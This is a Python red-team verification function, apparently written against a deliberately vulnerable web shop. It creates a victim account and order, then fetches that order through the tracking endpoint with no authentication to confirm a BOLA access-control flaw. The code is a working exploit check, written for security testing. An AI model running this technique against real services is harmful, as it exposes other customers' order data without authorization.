import secrets

from redteam.transport.client import TransportClient


def verify_bola_order_tracking(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms BOLA on order tracking only when another user's real order
    (with its real products and real total price) is returned to a request
    that supplies NO authentication at all — never a 401/403, and never
    an empty/echoed-only response.
    """
    client = TransportClient(run_id)
    suffix = secrets.token_hex(4)
    email = f"bola_{suffix}@example.com"
    password = "Password12345"

    # Victim creates a real order
    client.request(
        "POST", f"{base_url}/api/Users",
        json={"email": email, "password": password, "role": "customer"},
    )
    login = client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": email, "password": password},
    )
    data = login.json()["authentication"]
    token, bid = data["token"], data["bid"]

    client.request(
        "POST", f"{base_url}/api/BasketItems/",
        json={"BasketId": bid, "ProductId": 1, "quantity": 1},
        headers={"Authorization": f"Bearer {token}"},
    )
    checkout = client.request(
        "POST", f"{base_url}/rest/basket/{bid}/checkout",
        headers={"Authorization": f"Bearer {token}"},
    )
    order_id = checkout.json()["orderConfirmation"]

    # The attack: track the victim's order with NO auth at all
    unauth_client = TransportClient(run_id)
    resp = unauth_client.request("GET", f"{base_url}/rest/track-order/{order_id}")

    body = resp.text
    # Correlate against the actual total we charged (1.99 for 1x Apple Juice),
    # proving this is the real victim's order, not an echoed/fake response.
    confirmed = (
        resp.status_code == 200
        and '"products"' in body
        and '"totalPrice":1.99' in body
        and '"Apple Juice' in body
    )

    client.close()
    unauth_client.close()
    return {
        "confirmed": confirmed,
        "order_id": order_id,
        "status_code": resp.status_code,
        "body_preview": body[:400],
    }
